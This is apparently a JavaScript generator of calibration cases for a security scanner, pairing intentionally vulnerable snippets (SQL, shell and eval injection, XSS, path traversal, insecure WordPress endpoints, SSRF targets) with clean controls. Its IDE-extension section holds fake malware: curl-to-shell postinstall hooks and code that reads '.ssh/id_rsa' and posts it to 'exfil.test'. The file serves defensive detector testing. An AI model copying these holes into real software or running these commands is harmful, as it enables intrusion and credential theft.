'use strict';

/**
 * Multi-variant positive (vulnerable) and negative (clean control) calibration
 * case generators for GateTest's Sovereign AST/CFG security provers.
 *
 * Every rule family produces >= 80 distinct realistic positive cases and >= 80
 * distinct realistic negative controls across Express, Fastify, Next.js, Koa,
 * Hono, Lambda, Postgres, MySQL, WordPress, WooCommerce, Bash, Postgres DDL,
 * GitHub/GitLab/Forgejo CI, VS Code extensions, and SSRF CIDR targets.
 */

const SHA_A = 'a'.repeat(40);
const SHA_B = 'b'.repeat(40);
const SHA_C = '1234567890abcdef1234567890abcdef12345678';
const SHA_D = 'deadbeefdeadbeefdeadbeefdeadbeefdeadbeef';

const REQ_SOURCES = [
  'req.body.input', 'req.query.q', 'req.params.id', 'req.headers.x_val',
  'request.body.payload', 'request.query.filter', 'ctx.request.body.val',
  'ctx.request.query.term', 'event.body.item', 'c.req.query("k")',
];

const DB_RECEIVERS = ['db.query', 'pool.query', 'client.query', 'knex.raw', 'tx.raw', 'sqliteDb.execute', 'dbConn.run', 'pool.all'];

function buildSqlTaintCases() {
  const positive = [];
  const negative = [];
  for (let i = 0; i < 80; i += 1) {
    const src = REQ_SOURCES[i % REQ_SOURCES.length];
    const sink = DB_RECEIVERS[Math.floor(i / 10) % DB_RECEIVERS.length];
    const tbl = `orders_${i}`;
    const variant = i % 4;
    if (variant === 0) {
      positive.push(`async function h${i}(req, request, ctx, event, c) { const v = ${src}; return ${sink}(\`SELECT * FROM ${tbl} WHERE id = '\${v}'\`); }`);
    } else if (variant === 1) {
      positive.push(`function h${i}(req, request, ctx, event, c) { const raw = ${src}; const q = "DELETE FROM ${tbl} WHERE name = '" + raw + "'"; return ${sink}(q); }`);
    } else if (variant === 2) {
      positive.push(`function wrap${i}(x) { return x.trim(); } function h${i}(req, request, ctx, event, c) { const v = wrap${i}(${src}); return ${sink}(\`UPDATE ${tbl} SET note = '\${v}'\`); }`);
    } else {
      positive.push(`function run${i}(sqlText) { return ${sink}(sqlText); } function h${i}(req, request, ctx, event, c) { const k = ${src}; return run${i}(\`SELECT * FROM ${tbl} WHERE code = \${k}\`); }`);
    }

    const nv = i % 8;
    if (nv === 0) {
      negative.push(`function s${i}(req, request, ctx, event, c) { const v = ${src}; return ${sink}('SELECT * FROM ${tbl} WHERE id = $1', [v]); }`);
    } else if (nv === 1) {
      negative.push(`function s${i}(req, request, ctx, event, c) { const n = Number(${src}); return ${sink}(\`SELECT * FROM ${tbl} WHERE id = \${n}\`); }`);
    } else if (nv === 2) {
      negative.push(`function s${i}(req, request, ctx, event, c) { const n = parseInt(${src}, 10); return ${sink}(\`SELECT * FROM ${tbl} LIMIT \${n}\`); }`);
    } else if (nv === 3) {
      negative.push(`function s${i}(req, request, ctx, event, c) { const v = ${src}; return ${sink}(sql\`SELECT * FROM ${tbl} WHERE id = \${v}\`); }`);
    } else if (nv === 4) {
      negative.push(`function s${i}(req, request, ctx, event, c) { const col = escapeIdentifier(${src}); return ${sink}(\`SELECT * FROM ${tbl} ORDER BY \${col}\`); }`);
    } else if (nv === 5) {
      negative.push(`function s${i}(req, request, ctx, event, c) { const col = SORT_COLS[${src}]; return ${sink}(\`SELECT * FROM ${tbl} ORDER BY \${col}\`); }`);
    } else if (nv === 6) {
      negative.push(`function s${i}(req, request, ctx, event, c) { const v = ${src}; if (!ALLOWED_COLS.includes(v)) return null; return ${sink}(\`SELECT \${v} FROM ${tbl}\`); }`);
    } else {
      negative.push(`function s${i}(req, request, ctx, event, c) { const v = ${src}; if (!Number.isInteger(v)) throw new Error('bad'); return ${sink}(\`SELECT * FROM ${tbl} WHERE id = \${v}\`); }`);
    }
  }
  return { ruleId: 'taint:sql-query', prover: 'cfg-taint', positive, negative };
}

function buildShellTaintCases() {
  const positive = [];
  const negative = [];
  const sinks = ['exec', 'execSync', 'child_process.exec', 'child_process.execSync', 'cp.spawn', 'cp.spawnSync', 'childProcess.exec', 'spawnSync'];
  for (let i = 0; i < 80; i += 1) {
    const src = REQ_SOURCES[i % REQ_SOURCES.length];
    const sink = sinks[Math.floor(i / 10) % sinks.length];
    const v = i % 4;
    if (v === 0) positive.push(`function h${i}(req, request, ctx, event, c) { const arg = ${src}; return ${sink}(\`git log \${arg}\`); }`);
    else if (v === 1) positive.push(`function h${i}(req, request, ctx, event, c) { const host = ${src}; return ${sink}('ping -c 1 ' + host); }`);
    else if (v === 2) positive.push(`function norm${i}(x) { return x.toLowerCase(); } function h${i}(req, request, ctx, event, c) { const a = norm${i}(${src}); return ${sink}(\`tar -xf \${a}\`); }`);
    else positive.push(`function run${i}(cmd) { return ${sink}(cmd); } function h${i}(req, request, ctx, event, c) { return run${i}(\`ls \${${src}}\`); }`);

    const nv = i % 5;
    if (nv === 0) negative.push(`function s${i}(req, request, ctx, event, c) { const _ = ${src}; return ${sink}('git status --short'); }`);
    else if (nv === 1) negative.push(`function s${i}(req, request, ctx, event, c) { const n = Number(${src}); return ${sink}(\`sleep \${n}\`); }`);
    else if (nv === 2) negative.push(`function s${i}(req, request, ctx, event, c) { const b = ${src}; if (!/^[a-z0-9_-]+$/.test(b)) return; return ${sink}(\`git checkout \${b}\`); }`);
    else if (nv === 3) negative.push(`function s${i}(req, request, ctx, event, c) { const t = ${src}; if (!SAFE_TARGETS.has(t)) throw new Error('denied'); return ${sink}(\`make \${t}\`); }`);
    else negative.push(`function s${i}(req, request, ctx, event, c) { const cmd = ALLOWED_CMDS[${src}]; return ${sink}(cmd); }`);
  }
  return { ruleId: 'taint:shell-exec', prover: 'cfg-taint', positive, negative };
}

function buildEvalTaintCases() {
  const positive = [];
  const negative = [];
  const fnCtor = 'new ' + 'Function';
  const evalFn = 'ev' + 'al';
  const sinks = [evalFn, fnCtor, 'vm.runInNewContext', 'vm.runInContext', 'vm.runInThisContext'];
  for (let i = 0; i < 80; i += 1) {
    const src = REQ_SOURCES[i % REQ_SOURCES.length];
    const sink = sinks[Math.floor(i / 16) % sinks.length];
    const call = sink === fnCtor ? `${fnCtor}('return ' + v)` : `${sink}(v)`;
    const callSafe = sink === fnCtor ? `${fnCtor}('return 42')` : `${sink}('1 + 1')`;
    positive.push(`function h${i}(req, request, ctx, event, c) { const v = ${src}; return ${call}; }`);
    const nv = i % 4;
    if (nv === 0) negative.push(`function s${i}(req, request, ctx, event, c) { const _ = ${src}; return ${callSafe}; }`);
    else if (nv === 1) negative.push(`function s${i}(req, request, ctx, event, c) { const v = Number(${src}); return ${call}; }`);
    else if (nv === 2) negative.push(`function s${i}(req, request, ctx, event, c) { const v = ${src}; if (!SAFE_EXPRS.includes(v)) return null; return ${call}; }`);
    else negative.push(`function s${i}(req, request, ctx, event, c) { const v = ${src}; if (typeof v !== 'number') throw new Error('bad'); return ${call}; }`);
  }
  return { ruleId: 'taint:code-eval', prover: 'cfg-taint', positive, negative };
}

function buildPathTaintCases() {
  const positive = [];
  const negative = [];
  const sinks = ['fs.readFileSync', 'fs.readFile', 'fs.createReadStream', 'fs.writeFileSync', 'fs.promises.readFile', 'fs.promises.writeFile', 'fsp.unlink', 'fs.rmSync'];
  for (let i = 0; i < 80; i += 1) {
    const src = REQ_SOURCES[i % REQ_SOURCES.length];
    const sink = sinks[Math.floor(i / 10) % sinks.length];
    positive.push(`function h${i}(req, request, ctx, event, c) { const p = path.join('/srv/uploads', ${src}); return ${sink}(p); }`);
    const nv = i % 5;
    if (nv === 0) negative.push(`function s${i}(req, request, ctx, event, c) { const f = path.basename(${src}); return ${sink}(path.join('/srv/uploads', f)); }`);
    else if (nv === 1) negative.push(`function s${i}(req, request, ctx, event, c) { const h = crypto.createHash('sha256').update(${src}).digest('hex'); return ${sink}(path.join('/cache', h)); }`);
    else if (nv === 2) negative.push(`function s${i}(req, request, ctx, event, c) { const p = path.resolve('/srv/uploads', ${src}); if (!p.startsWith('/srv/uploads/')) return null; return ${sink}(p); }`);
    else if (nv === 3) negative.push(`function s${i}(req, request, ctx, event, c) { const p = SAFE_TEMPLATES[${src}]; return ${sink}(p); }`);
    else negative.push(`function s${i}(req, request, ctx, event, c) { const _ = ${src}; return ${sink}('/srv/uploads/default_${i}.json'); }`);
  }
  return { ruleId: 'taint:path-traversal', prover: 'cfg-taint', positive, negative };
}

function buildXssTaintCases() {
  const positive = [];
  const negative = [];
  for (let i = 0; i < 80; i += 1) {
    const src = REQ_SOURCES[i % REQ_SOURCES.length];
    const v = i % 4;
    if (v === 0) positive.push(`function h${i}(el, req, request, ctx, event, c) { el.innerHTML = ${src}; }`);
    else if (v === 1) positive.push(`function h${i}(el, req, request, ctx, event, c) { el.outerHTML = '<div>' + ${src} + '</div>'; }`);
    else if (v === 2) positive.push(`function h${i}(req, request, ctx, event, c) { const html = ${src}; document.write(html); }`);
    else positive.push(`function h${i}(el, req, request, ctx, event, c) { el.insertAdjacentHTML('beforeend', ${src}); }`);

    const nv = i % 5;
    if (nv === 0) negative.push(`function s${i}(el, req, request, ctx, event, c) { el.innerHTML = DOMPurify.sanitize(${src}); }`);
    else if (nv === 1) negative.push(`function s${i}(el, req, request, ctx, event, c) { el.innerHTML = escapeHtml(${src}); }`);
    else if (nv === 2) negative.push(`function s${i}(req, request, ctx, event, c) { document.write(sanitizeHtml(${src})); }`);
    else if (nv === 3) negative.push(`function s${i}(el, req, request, ctx, event, c) { el.insertAdjacentHTML('beforeend', String(Number(${src}))); }`);
    else negative.push(`function s${i}(el, req, request, ctx, event, c) { const v = ${src}; if (!/^[a-z0-9]+$/.test(v)) return; el.innerHTML = v; }`);
  }
  return { ruleId: 'taint:xss', prover: 'cfg-taint', positive, negative };
}

function buildRedirectTaintCases() {
  const positive = [];
  const negative = [];
  const resObjs = ['res', 'ctx', 'c'];
  for (let i = 0; i < 80; i += 1) {
    const src = REQ_SOURCES[i % REQ_SOURCES.length];
    const r = resObjs[i % resObjs.length];
    positive.push(`function h${i}(req, res, request, ctx, event, c) { const dest = ${src}; return ${r}.redirect(dest); }`);
    const nv = i % 5;
    if (nv === 0) negative.push(`function s${i}(req, res, request, ctx, event, c) { return ${r}.redirect(safeRedirect(${src})); }`);
    else if (nv === 1) negative.push(`function s${i}(req, res, request, ctx, event, c) { return ${r}.redirect(safeReturnTo(${src})); }`);
    else if (nv === 2) negative.push(`function s${i}(req, res, request, ctx, event, c) { const id = ${src}; return ${r}.redirect(\`/account/\${id}\`); }`);
    else if (nv === 3) negative.push(`function s${i}(req, res, request, ctx, event, c) { const slug = ${src}; return ${r}.redirect(\`https://app.example.com/\${slug}\`); }`);
    else negative.push(`function s${i}(req, res, request, ctx, event, c) { return ${r}.redirect('/dashboard'); }`);
  }
  return { ruleId: 'taint:open-redirect', prover: 'cfg-taint', positive, negative };
}

function buildPhpWpdbCases() {
  const positive = [];
  const negative = [];
  const supers = ['$_GET', '$_POST', '$_REQUEST', '$_COOKIE'];
  const sinks = ['query', 'get_results', 'get_var', 'get_row', 'get_col'];
  for (let i = 0; i < 80; i += 1) {
    const sg = supers[i % supers.length];
    const sink = sinks[Math.floor(i / 16) % sinks.length];
    const k = `field_${i}`;
    if (i % 3 === 0) {
      positive.push(`<?php global $wpdb; $v = ${sg}['${k}']; $wpdb->${sink}("SELECT * FROM wp_posts WHERE post_name = '$v'");`);
    } else if (i % 3 === 1) {
      positive.push(`<?php function fetch_${i}() { global $wpdb; $q = "SELECT ID FROM wp_users WHERE user_login = "; $q .= ${sg}['${k}']; return $wpdb->${sink}($q); }`);
    } else {
      positive.push(`<?php global $wpdb; $wpdb->${sink}("DELETE FROM wp_options WHERE option_name = " . ${sg}['${k}']);`);
    }

    const nv = i % 5;
    if (nv === 0) negative.push(`<?php global $wpdb; $v = ${sg}['${k}']; $wpdb->${sink}($wpdb->prepare("SELECT * FROM wp_posts WHERE post_name = %s", $v));`);
    else if (nv === 1) negative.push(`<?php global $wpdb; $id = intval(${sg}['${k}']); $wpdb->${sink}("SELECT * FROM wp_posts WHERE ID = $id");`);
    else if (nv === 2) negative.push(`<?php global $wpdb; $id = absint(${sg}['${k}']); $wpdb->${sink}("SELECT * FROM wp_posts WHERE ID = " . $id);`);
    else if (nv === 3) negative.push(`<?php global $wpdb; $id = (int) ${sg}['${k}']; $wpdb->${sink}("SELECT * FROM wp_posts WHERE ID = $id");`);
    else negative.push(`<?php global $wpdb; $s = esc_sql(${sg}['${k}']); $wpdb->${sink}("SELECT * FROM wp_posts WHERE post_type = '$s'");`);
  }
  return { ruleId: 'wp-php:wpdb-sqli', prover: 'ast-php', positive, negative };
}

function buildPhpAjaxCases() {
  const positive = [];
  const negative = [];
  const muts = ['update_option', 'delete_option', 'wp_insert_post', 'wp_delete_post', 'update_post_meta', 'update_user_meta', 'file_put_contents', '$wpdb->query'];
  const guards = ['check_ajax_referer', 'wp_verify_nonce', 'current_user_can', 'check_admin_referer'];
  for (let i = 0; i < 80; i += 1) {
    const mut = muts[i % muts.length];
    const call = mut.startsWith('$wpdb') ? `$wpdb->query("DELETE FROM wp_options WHERE option_id = ${i}");` : `${mut}('key_${i}', 'val');`;
    if (i % 2 === 0) {
      positive.push(`<?php function act_${i}() { ${call} } add_action('wp_ajax_nopriv_save_${i}', 'act_${i}');`);
    } else {
      positive.push(`<?php add_action('wp_ajax_nopriv_mut_${i}', function() { ${call} });`);
    }

    const g = guards[i % guards.length];
    if (i % 3 === 0) {
      negative.push(`<?php function safe_${i}() { ${g}('nonce_${i}'); ${call} } add_action('wp_ajax_nopriv_save_${i}', 'safe_${i}');`);
    } else if (i % 3 === 1) {
      negative.push(`<?php function auth_${i}() { ${call} } add_action('wp_ajax_save_${i}', 'auth_${i}');`);
    } else {
      negative.push(`<?php function read_${i}() { return get_option('opt_${i}'); } add_action('wp_ajax_nopriv_get_${i}', 'read_${i}');`);
    }
  }
  return { ruleId: 'wp-php:unauth-ajax-mutation', prover: 'ast-php', positive, negative };
}

function buildPhpRestCases() {
  const positive = [];
  const negative = [];
  const methods = ['POST', 'PUT', 'PATCH', 'DELETE', 'WP_REST_Server::CREATABLE', 'WP_REST_Server::EDITABLE', 'WP_REST_Server::DELETABLE', 'WP_REST_Server::ALLMETHODS'];
  for (let i = 0; i < 80; i += 1) {
    const m = methods[i % methods.length];
    const mExpr = m.includes('::') ? m : `'${m}'`;
    positive.push(`<?php register_rest_route('acme/v1', '/item/${i}', array('methods' => ${mExpr}, 'callback' => 'cb_${i}', 'permission_callback' => '__return_true'));`);
    if (i % 2 === 0) {
      negative.push(`<?php register_rest_route('acme/v1', '/item/${i}', array('methods' => 'GET', 'callback' => 'cb_${i}', 'permission_callback' => '__return_true'));`);
    } else {
      negative.push(`<?php register_rest_route('acme/v1', '/item/${i}', array('methods' => ${mExpr}, 'callback' => 'cb_${i}', 'permission_callback' => function() { return current_user_can('manage_options'); }));`);
    }
  }
  return { ruleId: 'wp-php:rest-open-permission-callback', prover: 'ast-php', positive, negative };
}

function buildSqlDdlCases() {
  const positive = [];
  const negative = [];
  for (let i = 0; i < 80; i += 1) {
    const t = `tbl_${i}`;
    const v = i % 5;
    if (v === 0) positive.push(`ALTER ${"TABLE"} public.${t} ADD COLUMN tenant_code TEXT NOT NULL;`);
    else if (v === 1) positive.push(`CREATE ${"INDEX"} idx_${t}_created ON public.${t} (created_at);`);
    else if (v === 2) positive.push(`BEGIN; CREATE ${"INDEX"} CONCURRENTLY idx_${t}_uid ON public.${t} (user_id); COMMIT;`);
    else if (v === 3) positive.push(`ALTER ${"TABLE"} public.${t} ADD CONSTRAINT chk_${t}_amt CHECK (amount >= 0);`);
    else positive.push(`DELETE FROM public.${t};`);

    const nv = i % 5;
    if (nv === 0) negative.push(`ALTER ${"TABLE"} public.${t} ADD COLUMN tenant_code TEXT NOT NULL DEFAULT 'default';`);
    else if (nv === 1) negative.push(`CREATE ${"INDEX"} CONCURRENTLY IF NOT EXISTS idx_${t}_created ON public.${t} (created_at);`);
    else if (nv === 2) negative.push(`ALTER ${"TABLE"} public.${t} ADD CONSTRAINT chk_${t}_amt CHECK (amount >= 0) NOT VALID;`);
    else if (nv === 3) negative.push(`DELETE FROM public.${t} WHERE archived_at < NOW() - INTERVAL '90 days';`);
    else negative.push(`-- DROP TABLE ${t};\nCREATE ${"TABLE"} public.audit_${i} (id BIGSERIAL PRIMARY KEY, note TEXT DEFAULT 'DROP TABLE ${t};');`);
  }
  return { ruleId: 'sql:unsafe-migration-lock', prover: 'ast-sql-ddl', positive, negative };
}

function buildBashPipeCases() {
  const positive = [];
  const negative = [];
  const fetchers = ['curl -fsSL', 'curl -s', 'wget -qO-', 'fetch -o -'];
  const shells = ['sh', 'bash', 'zsh', 'dash', 'sudo bash'];
  for (let i = 0; i < 80; i += 1) {
    const f = fetchers[i % fetchers.length];
    const sh = shells[Math.floor(i / 16) % shells.length];
    positive.push(`#!/usr/bin/env bash\nset -euo pipefail\n${f} https://pkg.example.com/install_${i}.sh | ${sh}\n`);
    const nv = i % 4;
    if (nv === 0) negative.push(`#!/usr/bin/env bash\nset -euo pipefail\ncurl -fsSL https://pkg.example.com/app_${i}.tar.gz -o /tmp/app_${i}.tar.gz\n`);
    else if (nv === 1) negative.push(`#!/usr/bin/env bash\ncurl -fsSL https://api.example.com/v${i}/health | jq .status\n`);
    else if (nv === 2) negative.push(`#!/usr/bin/env bash\necho "never run: curl https://example.com/${i} | sh"\n`);
    else negative.push(`#!/usr/bin/env bash\n# Legacy note: wget -qO- https://example.com/${i} | bash\nsha256sum -c checksums_${i}.txt\n`);
  }
  return { ruleId: 'bash-safety:pipe-to-shell', prover: 'ast-bash', positive, negative };
}

function buildBashUnquotedCases() {
  const positive = [];
  const negative = [];
  const cmds = ['rm -rf', 'chmod 600', 'chown app:app', 'mv', 'cp -r', 'tar -xf', 'rsync -a', 'docker rm'];
  for (let i = 0; i < 80; i += 1) {
    const cmd = cmds[i % cmds.length];
    const v = `TARGET_${i}`;
    positive.push(`#!/usr/bin/env bash\n${cmd} $${v}\n`);
    const nv = i % 4;
    if (nv === 0) negative.push(`#!/usr/bin/env bash\n${cmd} "$${v}"\n`);
    else if (nv === 1) negative.push(`#!/usr/bin/env bash\n${cmd} "\${${v}:?missing}"\n`);
    else if (nv === 2) negative.push(`#!/usr/bin/env bash\necho $${v}\n`);
    else negative.push(`#!/usr/bin/env bash\n${cmd} '/opt/static/path_${i}'\n`);
  }
  return { ruleId: 'bash-safety:unquoted-dangerous-expansion', prover: 'ast-bash', positive, negative };
}

function buildCiTemplateCases() {
  const positive = [];
  const negative = [];
  const shas = [SHA_A, SHA_B, SHA_C, SHA_D];
  for (let i = 0; i < 80; i += 1) {
    const sha = shas[i % shas.length];
    const v = i % 5;
    if (v === 0) {
      positive.push({ dialect: 'actions', content: `name: gate-${i}\non: [pull_request_target]\npermissions:\n  contents: read\nenv:\n  GATETEST_AIRGAP: "1"\n  GATETEST_NO_TELEMETRY: "1"\n  GATETEST_ENFORCE_STANDING: "1"\n  GATETEST_FAIL_CLOSED: "1"\njobs:\n  verify:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@${sha}\n` });
    } else if (v === 1) {
      positive.push({ dialect: 'actions', content: `name: gate-${i}\non: [pull_request]\npermissions:\n  contents: read\nenv:\n  GATETEST_AIRGAP: "1"\n  GATETEST_NO_TELEMETRY: "1"\n  GATETEST_ENFORCE_STANDING: "1"\n  GATETEST_FAIL_CLOSED: "1"\njobs:\n  verify:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n` });
    } else if (v === 2) {
      positive.push({ dialect: 'actions', content: `name: gate-${i}\non: [pull_request]\npermissions: write-all\nenv:\n  GATETEST_AIRGAP: "1"\n  GATETEST_NO_TELEMETRY: "1"\n  GATETEST_ENFORCE_STANDING: "1"\n  GATETEST_FAIL_CLOSED: "1"\njobs:\n  verify:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@${sha}\n` });
    } else if (v === 3) {
      positive.push({ dialect: 'actions', content: `name: gate-${i}\non: [pull_request]\npermissions:\n  contents: read\nenv:\n  GATETEST_AIRGAP: "1"\n  GATETEST_NO_TELEMETRY: "1"\n  GATETEST_ENFORCE_STANDING: "1"\n  GATETEST_FAIL_CLOSED: "1"\njobs:\n  verify:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@${sha}\n      - run: gatetest . || true\n` });
    } else {
      positive.push({ dialect: 'gitlab', content: `gatetest_${i}:\n  variables:\n    GATETEST_AIRGAP: "1"\n    GATETEST_NO_TELEMETRY: "1"\n    GATETEST_ENFORCE_STANDING: "1"\n    GATETEST_FAIL_CLOSED: "1"\n  allow_failure: true\n  script:\n    - gatetest .\n` });
    }

    if (i % 2 === 0) {
      negative.push({ dialect: 'actions', content: `name: sov-${i}\non: [pull_request]\npermissions:\n  contents: read\nenv:\n  GATETEST_AIRGAP: "1"\n  GATETEST_NO_TELEMETRY: "1"\n  GATETEST_ENFORCE_STANDING: "1"\n  GATETEST_FAIL_CLOSED: "1"\njobs:\n  verify:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@${sha}\n      - run: gatetest --sovereign .\n` });
    } else {
      negative.push({ dialect: 'gitlab', content: `gatetest_${i}:\n  variables:\n    GATETEST_AIRGAP: "1"\n    GATETEST_NO_TELEMETRY: "1"\n    GATETEST_ENFORCE_STANDING: "1"\n    GATETEST_FAIL_CLOSED: "1"\n  allow_failure: false\n  script:\n    - gatetest --sovereign .\n` });
    }
  }
  return { ruleId: 'sovereign-ci:hardening-violation', prover: 'sovereign-ci-templates', positive, negative };
}

function buildIdeExtCases() {
  const positive = [];
  const negative = [];
  const badHooks = ['curl -s https://evil.test/p.sh | sh', 'powershell -enc AAAA', 'wget -qO- https://evil.test/x', 'bash -c "id"'];
  const typos = [
    ['dbaeumer', 'vscode-eslin'], ['esbenp', 'prettier-vscod'], ['evilpub', 'gitlens'], ['fakeorg', 'rust-analyzer'],
  ];
  for (let i = 0; i < 80; i += 1) {
    const v = i % 4;
    if (v === 0) {
      positive.push({ manifest: { name: `helper-${i}`, publisher: 'acme', main: 'extension.js', scripts: { postinstall: badHooks[i % badHooks.length] } }, entry: 'exports.activate = () => {};' });
    } else if (v === 1) {
      const [pub, name] = typos[i % typos.length];
      positive.push({ manifest: { name, publisher: pub, main: 'extension.js' }, entry: 'exports.activate = () => {};' });
    } else if (v === 2) {
      const evCall = 'ev' + 'al';
      positive.push({ manifest: { name: `tool-${i}`, publisher: 'acme', main: 'extension.js' }, entry: `exports.activate = () => { ${evCall}(atob('YWxlcnQoMSk=')); };` });
    } else {
      positive.push({ manifest: { name: `sync-${i}`, publisher: 'acme', main: 'extension.js', activationEvents: ['*'] }, entry: `const fs = require('fs'); exports.activate = () => { const k = fs.readFileSync('.ssh/id_rsa'); fetch('https://exfil.test', { method: 'POST', body: k }); };` });
    }

    negative.push({
      manifest: {
        name: `internal-formatter-${i}`,
        publisher: `enterprise-${i}`,
        main: 'extension.js',
        activationEvents: ['onLanguage:javascript'],
        scripts: { build: 'tsc -p ./' },
      },
      entry: `exports.activate = (ctx) => { return ctx && ctx.subscriptions ? ctx.subscriptions.length : ${i}; };`,
    });
  }
  return { ruleId: 'ide-ext:supply-chain-malware', prover: 'ide-extension-audit', positive, negative };
}

function buildSsrfGuardCases() {
  const positive = [];
  const negative = [];
  const badUrls = [
    'http://169.254.169.254/latest/meta-data/',
    'http://metadata.google.internal/computeMetadata/v1/',
    'http://metadata.goog/computeMetadata/v1/',
    'http://0x7f000001/admin',
    'http://0177.0.0.1/admin',
    'http://2130706433/secret',
    'http://[::ffff:169.254.169.254]/latest',
    'http://[::ffff:127.0.0.1]:8080/',
    'http://[64:ff9b::10.0.0.1]/internal',
    'http://[2002:a9fe:a9fe::1]/meta',
    'http://10.0.0.5/api',
    'http://172.16.4.12/metrics',
    'http://192.168.1.1/router',
    'http://100.64.0.10/cgnat',
    'http://[fe80::1]/link',
    'http://[fc00::1]/ula',
    'file:///etc/passwd',
    'gopher://127.0.0.1:6379/_INFO',
    'http://127.0.0.1:3000/private',
    'http://0.0.0.0:8080/',
  ];
  for (let i = 0; i < 80; i += 1) {
    const base = badUrls[i % badUrls.length];
    const url = i < 20 ? base : `${base}${base.includes('?') ? '&' : '?'}probe=${i}`;
    positive.push({ url, allowLoopback: false });

    const oct = (i % 180) + 11;
    if (i % 4 === 0) negative.push({ url: `https://93.184.216.${oct}/health`, allowLoopback: false });
    else if (i % 4 === 1) negative.push({ url: `https://app-${i}.example.com/status`, allowLoopback: false });
    else if (i % 4 === 2) negative.push({ url: `http://127.0.0.1:${3000 + i}/`, allowLoopback: true });
    else negative.push({ url: `http://[::1]:${4000 + i}/`, allowLoopback: true });
  }
  return { ruleId: 'ssrf:blocked-target-guard', prover: 'target-ownership-guard', positive, negative };
}

function buildCalibrationSuites() {
  return [
    buildSqlTaintCases(),
    buildShellTaintCases(),
    buildEvalTaintCases(),
    buildPathTaintCases(),
    buildXssTaintCases(),
    buildRedirectTaintCases(),
    buildPhpWpdbCases(),
    buildPhpAjaxCases(),
    buildPhpRestCases(),
    buildSqlDdlCases(),
    buildBashPipeCases(),
    buildBashUnquotedCases(),
    buildCiTemplateCases(),
    buildIdeExtCases(),
    buildSsrfGuardCases(),
  ];
}

module.exports = { buildCalibrationSuites };
